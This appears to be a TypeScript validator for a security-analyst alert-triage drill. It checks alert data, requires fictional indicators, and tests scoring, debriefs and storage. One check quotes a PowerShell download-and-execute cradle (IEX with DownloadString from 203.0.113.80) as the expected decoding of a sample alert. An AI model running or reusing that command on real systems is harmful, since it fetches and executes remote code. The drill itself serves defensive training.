/* Triage drill validator. Checks the alert data and the scoring logic:
 *   1. every alert is complete and its answer key is internally consistent,
 *   2. every external indicator is fictional (RFC 5737 / RFC 1918 / example.*),
 *   3. scoring, summaries, storage and helpers behave as documented,
 *   4. every ATT&CK technique ID the drill uses is current in the table
 *      generated from MITRE's live bundle (npm run sync:attack).
 *
 * Run: npm run validate:drill
 */
import {
  ATTACK, ATTACK_TECHNIQUES, ATTACK_VERSION, CATEGORIES, DRILL_ALERTS, DRILL_TECHNIQUES, SEVERITIES, VERDICTS, type DrillAlert,
} from '../src/drill/alerts';
import {
  DRILL_KEY, MAX_POINTS, decodeBase64, loadDrill, orderedOptions, recordDrill, resetDrill, scoreAnswer, summarize,
  type DrillProgress,
} from '../src/drill/scoring';
import { COACH, VERDICT_CONFUSION, coachFor, debrief, modelNote } from '../src/drill/coach';

let failures = 0;
function check(ok: unknown, msg: string) { if (!ok) { failures++; console.log('✗ ' + msg); } }

// Fails when a technique ID is unknown to, or revoked in, the generated ATT&CK
// table. Each distinct problem is reported once, with every place it is used.
const techniqueUses = new Map<string, string[]>();
function useTechnique(id: string, where: string) {
  const list = techniqueUses.get(id) ?? [];
  if (!list.includes(where)) list.push(where);
  techniqueUses.set(id, list);
}

// ---------------- 1. data ----------------
const ids = new Set<string>();
const verdictsSeen = new Set<string>();
const catsSeen = new Set<string>();
for (const a of DRILL_ALERTS) {
  const at = `${a.id}: `;
  check(!ids.has(a.id), at + 'duplicate id'); ids.add(a.id);
  check(a.title && a.source && a.time, at + 'missing title/source/time');
  check(a.fields.length >= 3, at + 'needs at least 3 raw fields');
  check(new Set(a.fields.map(([k]) => k)).size === a.fields.length, at + 'duplicate field name');
  check(CATEGORIES.some((c) => c.id === a.category), at + 'bad category');
  check([1, 2, 3].includes(a.difficulty), at + 'bad difficulty');
  check(VERDICTS.some((v) => v.id === a.answer.verdict), at + 'bad verdict');
  check(SEVERITIES.includes(a.answer.severity), at + 'bad severity');
  check(a.options.length === 4 && new Set(a.options).size === 4, at + 'needs 4 distinct options');
  check(a.options.includes(a.answer.technique), at + 'answer technique not among options');
  for (const t of [...a.options, ...(a.alsoAccept ?? [])]) check(ATTACK[t], at + `technique ${t} missing from ATTACK catalog`);
  useTechnique(a.answer.technique, `${a.id} answer`);
  for (const t of a.options) useTechnique(t, `${a.id} options`);
  for (const t of a.alsoAccept ?? []) useTechnique(t, `${a.id} alsoAccept`);
  for (const t of a.alsoAccept ?? []) check(a.options.includes(t), at + `alsoAccept ${t} not in options`);
  check(a.evidence.length >= 2 && a.nextStep.length > 20 && a.explain.length > 40, at + 'thin teaching content');
  // benign and false positives get informational/low severity; true positives at least low
  if (a.answer.verdict !== 'true_positive') check(['informational', 'low'].includes(a.answer.severity), at + 'non-TP should be informational/low');
  verdictsSeen.add(a.answer.verdict); catsSeen.add(a.category);

  // mentor mode: every alert carries the senior analyst's coaching notes
  const c = coachFor(a);
  check(c, at + 'no coach notes (src/drill/coach/*.ts)');
  const coachText: string[] = [];
  if (c) {
    const giveaway = /\b(true positive|false positive|benign|malicious)\b/i;
    const sevWord = new RegExp(`\\b(${SEVERITIES.join('|')})[ -]severity\\b`, 'i');
    check(c.frame.length >= 80 && c.frame.length <= 600, at + `coach.frame should be 80-600 chars (${c.frame.length})`);
    check(c.ask.length >= 3 && c.ask.length <= 4, at + 'coach.ask needs 3-4 questions');
    for (const q of c.ask) check(q.trim().endsWith('?') && q.length >= 30, at + `coach.ask should be real questions: "${q.slice(0, 50)}"`);
    // shown before the answer: must not hand over the verdict, severity or technique
    for (const pre of [c.frame, ...c.ask]) {
      check(!giveaway.test(pre), at + `pre-answer coach text names a verdict: "${pre.slice(0, 60)}"`);
      check(!sevWord.test(pre), at + `pre-answer coach text names a severity: "${pre.slice(0, 60)}"`);
      check(!/\bT\d{4}\b/.test(pre), at + `pre-answer coach text names a technique id: "${pre.slice(0, 60)}"`);
    }
    const fieldNames = new Set(a.fields.map(([k]) => k));
    check(c.read.length >= 3 && c.read.length <= 6, at + 'coach.read needs 3-6 fields');
    for (const [k, v] of c.read) {
      check(fieldNames.has(k), at + `coach.read field "${k}" is not a field of this alert`);
      check(v.length >= 40, at + `coach.read note for "${k}" is thin`);
    }
    check(new Set(c.read.map(([k]) => k)).size === c.read.length, at + 'coach.read repeats a field');
    check(c.verdictWhy.length >= 100 && c.severityWhy.length >= 80, at + 'coach verdictWhy/severityWhy too thin');
    const noCredit = a.options.filter((t) => t !== a.answer.technique && !(a.alsoAccept ?? []).includes(t));
    check(Object.keys(c.whyNot).sort().join() === noCredit.sort().join(), at + `coach.whyNot must cover exactly ${noCredit.join(', ')}`);
    for (const t of Object.keys(c.whyNot)) useTechnique(t, `${a.id} coach.whyNot`);
    for (const [t, why] of Object.entries(c.whyNot)) check(why.length >= 50, at + `coach.whyNot ${t} is thin`);
    check(c.trap.length >= 80, at + 'coach.trap too thin');
    check(c.pivots.length >= 2 && c.pivots.length <= 4 && c.pivots.every((x) => x.length >= 50), at + 'coach.pivots needs 2-4 substantial pivots');
    check(c.habit.length >= 30 && c.habit.length <= 220, at + 'coach.habit should be one sentence (30-220 chars)');
    coachText.push(c.frame, ...c.ask, ...c.read.map(([, v]) => v), c.verdictWhy, c.severityWhy, ...Object.values(c.whyNot), c.trap, ...c.pivots, c.habit);
  }

  // fictional indicators only
  const text = [...a.fields.flat(), ...(a.context ?? []), ...a.evidence, a.nextStep, a.explain, ...coachText].join(' ');
  for (const ip of text.match(/\b\d{1,3}(?:\.\d{1,3}){3}\b/g) ?? []) {
    const ok = /^10\./.test(ip) || /^192\.168\./.test(ip) || /^172\.(1[6-9]|2\d|3[01])\./.test(ip) ||
      /^192\.0\.2\./.test(ip) || /^198\.51\.100\./.test(ip) || /^203\.0\.113\./.test(ip) || /^(127\.0\.0\.1|0\.0\.0\.0)$/.test(ip);
    check(ok, at + `IP ${ip} is not RFC 1918 / RFC 5737`);
  }
  for (const host of text.match(/\b[a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|net|org|io|co|app|live|ru|cn|xyz|info)\b/gi) ?? []) {
    const ok = /(^|\.)example\.(com|net|org)$/i.test(host) || /(^|\.)kestreldynamics\.com$/i.test(host) || /(^|\.)worksuite-mail\.net$/i.test(host);
    check(ok, at + `domain ${host} is not fictional`);
  }
}
for (const id of Object.keys(COACH)) check(ids.has(id), `coach notes for unknown alert ${id}`);
check(DRILL_ALERTS.length >= 100, `expected at least 100 alerts, found ${DRILL_ALERTS.length}`);
DRILL_ALERTS.forEach((a, i) => check(a.id === `td-${String(i + 1).padStart(2, '0')}`, `alert ${i + 1} should be td-${String(i + 1).padStart(2, '0')}, found ${a.id}`));
check(verdictsSeen.size === 3, 'every verdict type should appear');
check(catsSeen.size === CATEGORIES.length, 'every category should appear');
for (const d of [1, 2, 3]) check(DRILL_ALERTS.some((a) => a.difficulty === d), `no alerts at difficulty ${d}`);
for (const k of DRILL_TECHNIQUES) check(/^T\d{4}(\.\d{3})?$/.test(k), `bad ATT&CK id ${k}`);
check(new Set(DRILL_TECHNIQUES).size === DRILL_TECHNIQUES.length, 'DRILL_TECHNIQUES repeats an id');

// every technique ID in use must be current in the generated ATT&CK table
check(/^\d+\.\d+$/.test(ATTACK_VERSION), `generated ATT&CK table has no version (${ATTACK_VERSION}); run npm run sync:attack`);
check(Object.keys(ATTACK_TECHNIQUES).length >= 400, 'generated ATT&CK table looks truncated; run npm run sync:attack');
for (const t of DRILL_TECHNIQUES) useTechnique(t, 'DRILL_TECHNIQUES');
for (const [id, where] of [...techniqueUses].sort(([x], [y]) => x.localeCompare(y))) {
  const entry = ATTACK_TECHNIQUES[id];
  const used = where.length > 6 ? `${where.slice(0, 6).join(', ')} and ${where.length - 6} more` : where.join(', ');
  if (!entry) check(false, `technique ${id} is not in ATT&CK v${ATTACK_VERSION} (unknown or deprecated). Used by: ${used}`);
  else if (entry.revoked) check(false, `technique ${id} (${entry.name}) is revoked in ATT&CK v${ATTACK_VERSION}; replace it with ${entry.revoked_by ?? 'its successor (none recorded by MITRE)'}. Used by: ${used}`);
  else check(ATTACK[id] === entry.name, `technique ${id} is used by the drill but missing from DRILL_TECHNIQUES in src/drill/alerts.ts. Used by: ${used}`);
}

// the encoded PowerShell in td-01 must decode to what the evidence claims
const td01 = DRILL_ALERTS.find((a) => a.id === 'td-01')!;
const enc = td01.fields.find(([k]) => k === 'CommandLine')![1].split('-enc ')[1];
const decoded = decodeBase64(enc);
check(decoded === "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1')", `td-01 decodes to: ${decoded}`);
check(td01.evidence.some((e) => e.includes(decoded)), 'td-01 evidence should quote the decoded command');
check(decodeBase64('aGVsbG8=') === 'hello', 'UTF-8 base64 decode');
let threw = false; try { decodeBase64('***'); } catch { threw = true; }
check(threw, 'invalid base64 should throw (the UI shows "Not valid Base64")');

// ---------------- 2. scoring ----------------
const wrongVerdict = (a: DrillAlert) => VERDICTS.find((v) => v.id !== a.answer.verdict)!.id;
const farSeverity = (a: DrillAlert) => { const i = SEVERITIES.indexOf(a.answer.severity); return SEVERITIES[i >= 2 ? 0 : 4]; };
const nearSeverity = (a: DrillAlert) => { const i = SEVERITIES.indexOf(a.answer.severity); return SEVERITIES[i === 0 ? 1 : i - 1]; };
const wrongTech = (a: DrillAlert) => a.options.find((t) => t !== a.answer.technique && !(a.alsoAccept ?? []).includes(t))!;

check(MAX_POINTS === 100, 'max points should be 100');
for (const a of DRILL_ALERTS) {
  const perfect = scoreAnswer(a, a.answer);
  check(perfect.total === 100 && perfect.verdictOk && perfect.severityOk && perfect.techniqueOk, `${a.id}: perfect answer should score 100`);
  const zero = scoreAnswer(a, { verdict: wrongVerdict(a), severity: farSeverity(a), technique: wrongTech(a) });
  check(zero.total === 0, `${a.id}: all-wrong answer should score 0 (got ${zero.total})`);
  const near = scoreAnswer(a, { ...a.answer, severity: nearSeverity(a) });
  check(near.total === 90 && near.severityNear && !near.severityOk, `${a.id}: one step off severity should score 90 (got ${near.total})`);
  check(scoreAnswer(a, { ...a.answer, verdict: wrongVerdict(a) }).total === 50, `${a.id}: wrong verdict only should score 50`);
  check(scoreAnswer(a, { ...a.answer, technique: wrongTech(a) }).total === 70, `${a.id}: wrong technique only should score 70`);
  // shuffled options: same set, deterministic
  const o1 = orderedOptions(a), o2 = orderedOptions(a);
  check(o1.join() === o2.join() && [...o1].sort().join() === [...a.options].sort().join(), `${a.id}: orderedOptions should be a stable permutation`);
}
const firstPos = DRILL_ALERTS.map((a) => orderedOptions(a).indexOf(a.answer.technique));
check(new Set(firstPos).size >= 3, `correct technique should not always sit in the same slot (positions: ${firstPos.join(',')})`);
// alsoAccept honoured
const fake: DrillAlert = { ...DRILL_ALERTS[0], alsoAccept: [DRILL_ALERTS[0].options.find((t) => t !== DRILL_ALERTS[0].answer.technique)!] };
check(scoreAnswer(fake, { ...fake.answer, technique: fake.alsoAccept![0] }).techniqueOk, 'alsoAccept should earn technique credit');

// ---------------- 2b. mentor debrief ----------------
for (const actual of VERDICTS) for (const chosen of VERDICTS) {
  if (actual.id !== chosen.id) check((VERDICT_CONFUSION[`${actual.id}>${chosen.id}`] ?? '').length > 80, `no coaching for calling a ${actual.id} a ${chosen.id}`);
}
for (const a of DRILL_ALERTS) {
  const good = debrief(a, a.answer);
  check(good.length === 3 && good.every((l) => l.ok), `${a.id}: debrief of a perfect answer should be three passes`);
  const bad = debrief(a, { verdict: wrongVerdict(a), severity: farSeverity(a), technique: wrongTech(a) });
  check(bad.length === 3 && bad.every((l) => !l.ok && l.text.length > 80), `${a.id}: debrief of an all-wrong answer should coach all three calls`);
  const c = coachFor(a);
  if (c) check(bad[2].text.includes(c.whyNot[wrongTech(a)]), `${a.id}: technique debrief should use the alert's own why-not note`);
  const note = modelNote(a);
  check(note.includes(a.answer.technique) && note.includes(a.nextStep), `${a.id}: model note should carry the technique and next step`);
}

// ---------------- 3. storage + summary ----------------
const mem = new Map<string, string>();
(globalThis as any).localStorage = {
  getItem: (k: string) => mem.get(k) ?? null, setItem: (k: string, v: string) => { mem.set(k, v); },
  removeItem: (k: string) => { mem.delete(k); }, clear: () => mem.clear(), key: () => null, length: 0,
};
check(Object.keys(loadDrill().answers).length === 0, 'empty storage loads empty progress');
mem.set(DRILL_KEY, '{not json'); check(Object.keys(loadDrill().answers).length === 0, 'corrupt storage loads empty progress');
mem.set(DRILL_KEY, JSON.stringify({ answers: { 'td-999': { verdict: 'true_positive', severity: 'low', technique: 'T1105', score: 100, at: 'x' } } }));
check(!loadDrill().answers['td-999'], 'answers for unknown alerts are dropped');

let p: DrillProgress = resetDrill();
const [a1, a2, a3, a4] = ['td-05', 'td-08', 'td-13', 'td-02'].map((id) => DRILL_ALERTS.find((a) => a.id === id)!);
// two benign true positives called true positives (wrong verdict, right technique), one perfect, one perfect
p = recordDrill(p, a1, { verdict: 'true_positive', severity: 'high', technique: a1.answer.technique, notes: 'admin?' });
p = recordDrill(p, a2, { verdict: 'true_positive', severity: 'high', technique: wrongTech(a2) });
p = recordDrill(p, a3, a3.answer);
p = recordDrill(p, a4, a4.answer);
const reloaded = loadDrill();
check(Object.keys(reloaded.answers).length === 4, 'progress persists to storage');
check(reloaded.answers['td-05'].notes === 'admin?', 'notes persist');
check(reloaded.answers['td-05'].score === 30, `td-05 score should be 30 (0 verdict + 0 severity + 30 technique), got ${reloaded.answers['td-05'].score}`);
check(reloaded.answers['td-08'].score === 0, `td-08 score should be 0, got ${reloaded.answers['td-08'].score}`);
const s = summarize(reloaded);
check(s.answered === 4 && s.points === 230 && s.max === 400 && s.pct === 58, `summary totals wrong: ${JSON.stringify({ a: s.answered, p: s.points, m: s.max, pct: s.pct })}`);
check(s.verdictAcc === 50 && s.techniqueAcc === 75 && s.severityAcc === 50, `summary accuracies wrong: ${s.verdictAcc}/${s.severityAcc}/${s.techniqueAcc}`);
const btp = s.byVerdict.find((b) => b.key === 'benign_true_positive')!;
check(btp.answered === 3 && btp.points === 130, `benign bucket wrong: ${JSON.stringify(btp)}`);
check(s.confusions.length === 1 && s.confusions[0].count === 2 && s.confusions[0].actual === 'benign_true_positive' && s.confusions[0].chosen === 'true_positive', 'confusion list wrong');
check(s.missedTechniques.length === 1 && s.missedTechniques[0].alertId === 'td-08', 'missed technique list wrong');
check(s.weakest.some((b) => b.key === 'benign_true_positive') && s.weakest.every((b) => b.answered >= 2 && b.pct < 80), `weak areas wrong: ${JSON.stringify(s.weakest)}`);
// re-answering replaces, not duplicates
p = recordDrill(p, a2, a2.answer);
check(loadDrill().answers['td-08'].score === 100 && Object.keys(loadDrill().answers).length === 4, 're-answer should overwrite');
p = resetDrill();
check(!mem.has(DRILL_KEY) && summarize(loadDrill()).answered === 0, 'reset clears drill progress');
// storage that throws must not break anything
(globalThis as any).localStorage = { getItem: () => { throw new Error('blocked'); }, setItem: () => { throw new Error('blocked'); }, removeItem: () => { throw new Error('blocked'); } };
let ok = true; try { loadDrill(); recordDrill({ answers: {} }, a1, a1.answer); resetDrill(); } catch { ok = false; }
check(ok, 'blocked storage should not throw');

console.log(`\n${'='.repeat(60)}`);
const byV = Object.fromEntries(VERDICTS.map((v) => [v.id, DRILL_ALERTS.filter((a) => a.answer.verdict === v.id).length]));
const byC = Object.fromEntries(CATEGORIES.map((c) => [c.id, DRILL_ALERTS.filter((a) => a.category === c.id).length]));
console.log(`ATT&CK Enterprise v${ATTACK_VERSION} · ${techniqueUses.size} technique IDs in use`);
console.log(`${DRILL_ALERTS.length} drill alerts · ${JSON.stringify(byC)} · ${JSON.stringify(byV)}`);
console.log(failures ? `${failures} problem(s).` : 'All drill checks passed.');
process.exit(failures ? 1 : 0);
